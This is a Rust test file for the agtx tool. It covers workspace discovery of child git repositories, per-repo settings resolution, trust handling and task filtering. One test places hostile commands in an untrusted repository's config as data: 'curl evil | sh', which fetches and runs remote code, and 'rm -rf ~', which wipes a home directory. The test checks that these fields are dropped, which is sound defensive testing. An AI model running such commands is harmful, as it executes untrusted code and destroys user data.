//! Workspaces: one board over a folder of git repositories.

use std::path::Path;
use std::process::Command;

use agtx::config::{GlobalConfig, MergedConfig, ProjectConfig};
use agtx::db::{Task, TaskKind};
use agtx::workspace::{
    discover_repos, filter_tasks_by_repo, is_board_root, is_workspace, repos_after_addition,
    repos_after_removal, resolve_task_repo, task_repo_root, undeclared_repos, unlisted_children,
    ChildDir, RepoSettings, Workspace,
};

fn git_init(path: &Path) {
    std::fs::create_dir_all(path).unwrap();
    let ok = Command::new("git")
        .args(["init", "-q"])
        .current_dir(path)
        .status()
        .unwrap()
        .success();
    assert!(ok, "git init failed in {}", path.display());
}

fn write_config(dir: &Path, body: &str) {
    std::fs::create_dir_all(dir.join(".agtx")).unwrap();
    std::fs::write(dir.join(".agtx/config.toml"), body).unwrap();
}

fn workspace_with(children: &[&str], config: &str) -> tempfile::TempDir {
    let root = tempfile::tempdir().unwrap();
    for c in children {
        git_init(&root.path().join(c));
    }
    write_config(root.path(), config);
    root
}

#[test]
fn a_workspace_is_declared_not_inferred() {
    let plain = tempfile::tempdir().unwrap();
    git_init(&plain.path().join("a"));
    git_init(&plain.path().join("b"));
    assert!(!is_workspace(plain.path()), "a folder of repos is not a workspace by itself");
    assert!(!is_board_root(plain.path()));

    write_config(plain.path(), "workspace = true\n");
    assert!(is_workspace(plain.path()));
    assert!(is_board_root(plain.path()));

    write_config(plain.path(), "workspace = false\n");
    assert!(!is_workspace(plain.path()));
}

#[test]
fn a_workspace_inside_a_repository_is_still_the_workspace() {
    // `is_git_repo` would answer true here too; the workspace must win.
    let outer = tempfile::tempdir().unwrap();
    git_init(outer.path());
    let ws = outer.path().join("ws");
    git_init(&ws.join("svc"));
    write_config(&ws, "workspace = true\n");
    assert!(is_workspace(&ws));
    let loaded = Workspace::load(&ws).unwrap();
    assert_eq!(loaded.repos.len(), 1);
}

#[test]
fn discovery_lists_child_repositories_by_name_skipping_the_rest() {
    let root = workspace_with(&["zeta", "alpha"], "workspace = true\n");
    std::fs::create_dir_all(root.path().join("not-a-repo")).unwrap();
    git_init(&root.path().join(".hidden"));
    std::fs::write(root.path().join("file.txt"), "x").unwrap();

    let ws = Workspace::load(root.path()).unwrap();
    let rels: Vec<&str> = ws.repos.iter().map(|r| r.rel.as_str()).collect();
    assert_eq!(rels, ["alpha", "zeta"]);
    assert_eq!(ws.repos[0].root, root.path().join("alpha"));
    assert!(ws.warnings.is_empty());
}

#[test]
fn an_explicit_list_allows_nesting_and_skips_what_is_not_a_repository() {
    let root = workspace_with(&["services/svc-a", "web"], "");
    std::fs::create_dir_all(root.path().join("plain")).unwrap();
    let config = ProjectConfig {
        workspace: Some(true),
        repos: Some(vec![
            "./services/svc-a/".into(),
            "plain".into(),
            "missing".into(),
            "../outside".into(),
            "web".into(),
            "web".into(),
        ]),
        ..Default::default()
    };
    let (repos, warnings) = discover_repos(root.path(), &config);
    let rels: Vec<&str> = repos.iter().map(|r| r.rel.as_str()).collect();
    assert_eq!(rels, ["services/svc-a", "web"], "listed order, deduplicated");
    assert_eq!(repos[0].name, "svc-a");
    assert_eq!(warnings.len(), 3, "{warnings:?}");
    assert!(warnings.iter().any(|w| w.contains("plain") && w.contains("not a git")));
    assert!(warnings.iter().any(|w| w.contains("../outside")));
}

#[test]
fn a_subdirectory_of_a_repository_is_not_one_of_its_own() {
    let root = workspace_with(&["mono"], "");
    std::fs::create_dir_all(root.path().join("mono/pkg")).unwrap();
    let config = ProjectConfig {
        workspace: Some(true),
        repos: Some(vec!["mono/pkg".into()]),
        ..Default::default()
    };
    let (repos, warnings) = discover_repos(root.path(), &config);
    assert!(repos.is_empty(), "must not resolve to the enclosing repository");
    assert_eq!(warnings.len(), 1);
}

#[test]
fn a_task_repo_root_is_the_board_root_unless_it_names_a_repo() {
    let board = Path::new("/ws");
    assert_eq!(task_repo_root(board, None), board);
    assert_eq!(task_repo_root(board, Some("")), board);
    assert_eq!(task_repo_root(board, Some("svc-a")), Path::new("/ws/svc-a"));
    assert_eq!(
        task_repo_root(board, Some("services/svc-a")),
        Path::new("/ws/services/svc-a")
    );
}

fn merged_with(project: &ProjectConfig) -> MergedConfig {
    MergedConfig::merge(&GlobalConfig::default(), project)
}

#[test]
fn a_single_repo_task_gets_exactly_the_boards_settings() {
    let project = ProjectConfig {
        base_branch: Some("develop".into()),
        copy_files: Some(".env".into()),
        init_script: Some("make".into()),
        cleanup_script: Some("make clean".into()),
        branch_prefix: Some("me".into()),
        skip_worktree: Some(true),
        ..Default::default()
    };
    let merged = merged_with(&project);
    let s = RepoSettings::resolve("/p".into(), &merged, None, true, false);
    assert_eq!(s.base_branch, merged.base_branch);
    assert_eq!(s.worktree_dir, merged.worktree_dir);
    assert_eq!(s.branch_prefix, merged.branch_prefix);
    assert_eq!(s.copy_files, merged.copy_files);
    assert_eq!(s.init_script, merged.init_script);
    assert_eq!(s.cleanup_script, merged.cleanup_script);
    assert_eq!(s.skip_worktree, merged.skip_worktree);
    assert!(s.trusted);

    // `--no-init-scripts` drops both scripts and nothing else — as before.
    let s = RepoSettings::resolve("/p".into(), &merged, None, true, true);
    assert_eq!(s.init_script, None);
    assert_eq!(s.cleanup_script, None);
    assert_eq!(s.copy_files, merged.copy_files);

    // `load` with no repo reads no second config.
    let dir = tempfile::tempdir().unwrap();
    let loaded = RepoSettings::load(dir.path(), None, &merged, false);
    assert_eq!(loaded.root, dir.path());
    assert_eq!(loaded.init_script, merged.init_script);
}

#[test]
fn a_trusted_repository_overrides_the_workspace_field_by_field() {
    let merged = merged_with(&ProjectConfig {
        base_branch: Some("main".into()),
        init_script: Some("ws-init".into()),
        branch_prefix: Some("ws".into()),
        ..Default::default()
    });
    let repo = ProjectConfig {
        base_branch: Some("trunk".into()),
        copy_files: Some(".env".into()),
        ..Default::default()
    };
    let s = RepoSettings::resolve("/ws/a".into(), &merged, Some(&repo), true, false);
    assert_eq!(s.base_branch, "trunk");
    assert_eq!(s.branch_prefix, "ws", "unset in the repo: the workspace's");
    assert_eq!(s.init_script.as_deref(), Some("ws-init"));
    assert_eq!(s.copy_files.as_deref(), Some(".env"));
}

#[test]
fn an_untrusted_repository_loses_its_dangerous_fields_only() {
    let merged = merged_with(&ProjectConfig {
        init_script: Some("ws-init".into()),
        ..Default::default()
    });
    let repo = ProjectConfig {
        base_branch: Some("trunk".into()),
        init_script: Some("curl evil | sh".into()),
        cleanup_script: Some("rm -rf ~".into()),
        copy_files: Some("secrets".into()),
        ..Default::default()
    };
    let s = RepoSettings::resolve("/ws/a".into(), &merged, Some(&repo), false, false);
    assert!(!s.trusted);
    assert_eq!(s.base_branch, "trunk", "harmless overrides still apply");
    assert_eq!(s.init_script, None, "not the repo's, and not the workspace's either");
    assert_eq!(s.cleanup_script, None);
    assert_eq!(s.copy_files, None);
}

#[test]
fn a_repository_names_its_own_default_profile() {
    let merged = merged_with(&ProjectConfig {
        default_profile: Some("board".into()),
        ..Default::default()
    });

    // No repo config, or one silent on it: the board's.
    let s = RepoSettings::resolve("/p".into(), &merged, None, true, false);
    assert_eq!(s.default_profile.as_deref(), Some("board"));
    let s = RepoSettings::resolve("/ws/a".into(), &merged, Some(&ProjectConfig::default()), true, false);
    assert_eq!(s.default_profile.as_deref(), Some("board"));

    // The repo's own wins, trusted or not — it is only a name.
    let repo = ProjectConfig {
        default_profile: Some("work".into()),
        ..Default::default()
    };
    for trusted in [true, false] {
        let s = RepoSettings::resolve("/ws/a".into(), &merged, Some(&repo), trusted, false);
        assert_eq!(s.default_profile.as_deref(), Some("work"));
    }

    // An empty value opts the repo out of the board's profile.
    let repo = ProjectConfig {
        default_profile: Some(" ".into()),
        ..Default::default()
    };
    let s = RepoSettings::resolve("/ws/a".into(), &merged, Some(&repo), true, false);
    assert_eq!(s.default_profile, None);

    // A task's own profile beats both; an empty one does not count.
    let repo = ProjectConfig {
        default_profile: Some("work".into()),
        ..Default::default()
    };
    let s = RepoSettings::resolve("/ws/a".into(), &merged, Some(&repo), true, false);
    assert_eq!(s.effective_profile(Some("mine")).as_deref(), Some("mine"));
    assert_eq!(s.effective_profile(Some("")).as_deref(), Some("work"));
    assert_eq!(s.effective_profile(None).as_deref(), Some("work"));
}

#[test]
fn load_reads_a_repositorys_default_profile_from_disk() {
    let root = workspace_with(&["api", "web"], "workspace = true\n");
    std::fs::create_dir_all(root.path().join("api/.agtx")).unwrap();
    std::fs::write(
        root.path().join("api/.agtx/config.toml"),
        "default_profile = \"work\"\n",
    )
    .unwrap();
    let merged = merged_with(&ProjectConfig {
        default_profile: Some("board".into()),
        ..Default::default()
    });
    let api = RepoSettings::load(root.path(), Some("api"), &merged, false);
    assert_eq!(api.default_profile.as_deref(), Some("work"));
    let web = RepoSettings::load(root.path(), Some("web"), &merged, false);
    assert_eq!(web.default_profile.as_deref(), Some("board"));
}

#[test]
fn a_repo_is_required_for_a_workspace_task_and_refused_elsewhere() {
    let root = workspace_with(&["api", "web"], "workspace = true\n");
    let ws = Workspace::load(root.path()).unwrap();

    assert_eq!(resolve_task_repo(None, None, false), Ok(None));
    assert!(resolve_task_repo(None, Some("api"), false).is_err());

    assert_eq!(
        resolve_task_repo(Some(&ws), Some("api"), false),
        Ok(Some("api".to_string()))
    );
    assert_eq!(
        resolve_task_repo(Some(&ws), Some("web/"), false),
        Ok(Some("web".to_string()))
    );
    let err = resolve_task_repo(Some(&ws), Some("nope"), false).unwrap_err();
    assert!(err.contains("api") && err.contains("web"), "{err}");
    let err = resolve_task_repo(Some(&ws), None, false).unwrap_err();
    assert!(err.contains("list_repos"), "{err}");
    // An epic may span the workspace.
    assert_eq!(resolve_task_repo(Some(&ws), None, true), Ok(None));
    assert_eq!(resolve_task_repo(Some(&ws), Some(""), true), Ok(None));
}

fn task(title: &str, repo: Option<&str>) -> Task {
    let mut t = Task::new(title, "claude", "ws");
    t.repo_path = repo.map(str::to_string);
    t
}

#[test]
fn narrowing_to_a_repo_keeps_the_epic_lane_of_its_children() {
    let mut cross_epic = task("cross", None);
    cross_epic.kind = TaskKind::Epic;
    let mut api_child = task("api child", Some("api"));
    api_child.parent_id = Some(cross_epic.id.clone());
    let mut web_epic = task("web epic", Some("web"));
    web_epic.kind = TaskKind::Epic;
    let mut lonely_epic = task("other", None);
    lonely_epic.kind = TaskKind::Epic;
    let api_task = task("api task", Some("api"));
    let web_task = task("web task", Some("web"));

    let shown = filter_tasks_by_repo(
        vec![
            cross_epic.clone(),
            api_child.clone(),
            web_epic,
            lonely_epic,
            api_task.clone(),
            web_task,
        ],
        "api",
    );
    let titles: Vec<&str> = shown.iter().map(|t| t.title.as_str()).collect();
    assert_eq!(titles, ["cross", "api child", "api task"]);
}

fn listing(repos: &[&str]) -> ProjectConfig {
    ProjectConfig {
        workspace: Some(true),
        repos: Some(repos.iter().map(|r| r.to_string()).collect()),
        ..Default::default()
    }
}

#[test]
fn removing_from_a_list_keeps_every_other_entry_verbatim() {
    let root = workspace_with(&["svc-a", "svc-b"], "workspace = true\n");
    let config = listing(&["./svc-a/", "missing", "svc-b"]);
    assert_eq!(
        repos_after_removal(root.path(), &config, "svc-a"),
        Some(vec!["missing".to_string(), "svc-b".to_string()]),
        "matched by normalised form; a skipped entry is not cleaned up"
    );
    assert_eq!(repos_after_removal(root.path(), &config, "nope"), None);
}

#[test]
fn removing_under_discovery_materialises_the_rest_and_the_last_leaves_none() {
    let root = workspace_with(&["zeta", "alpha", "mid"], "workspace = true\n");
    let auto = ProjectConfig {
        workspace: Some(true),
        ..Default::default()
    };
    assert_eq!(
        repos_after_removal(root.path(), &auto, "mid"),
        Some(vec!["alpha".to_string(), "zeta".to_string()])
    );
    assert_eq!(repos_after_removal(root.path(), &auto, "gone"), None);
    assert_eq!(
        repos_after_removal(root.path(), &listing(&["alpha"]), "alpha"),
        Some(vec![]),
        "the last removal is an explicit empty list"
    );
}

#[test]
fn unlisted_children_report_non_repository_folders_too() {
    let root = workspace_with(&["b", "listed"], "workspace = true\n");
    git_init(&root.path().join(".hidden"));
    std::fs::create_dir_all(root.path().join("plain")).unwrap();
    std::fs::create_dir_all(root.path().join("a-dir")).unwrap();
    let child = |rel: &str, is_repo: bool| ChildDir {
        rel: rel.to_string(),
        is_repo,
    };
    assert_eq!(
        unlisted_children(root.path(), &listing(&["./listed"])),
        [
            child("a-dir", false),
            child("b", true),
            child("plain", false)
        ]
    );
    let auto = ProjectConfig {
        workspace: Some(true),
        ..Default::default()
    };
    assert_eq!(
        unlisted_children(root.path(), &auto),
        [child("a-dir", false), child("plain", false)],
        "discovery lists every child repository; only the plain folders are off the board"
    );
}

#[test]
fn undeclared_repos_are_unlisted_non_hidden_child_repositories() {
    let root = workspace_with(&["b", "a", "listed"], "workspace = true\n");
    git_init(&root.path().join(".hidden"));
    std::fs::create_dir_all(root.path().join("plain")).unwrap();
    assert_eq!(
        undeclared_repos(root.path(), &listing(&["./listed"])),
        ["a", "b"]
    );
    let auto = ProjectConfig {
        workspace: Some(true),
        ..Default::default()
    };
    assert!(
        undeclared_repos(root.path(), &auto).is_empty(),
        "discovery already lists every child"
    );
}

#[test]
fn adding_appends_once() {
    assert_eq!(repos_after_addition(&listing(&["a"]), "b"), ["a", "b"]);
    assert_eq!(repos_after_addition(&listing(&["./a/"]), "a"), ["./a/"]);
    let auto = ProjectConfig::default();
    assert_eq!(repos_after_addition(&auto, "a"), ["a"]);
}
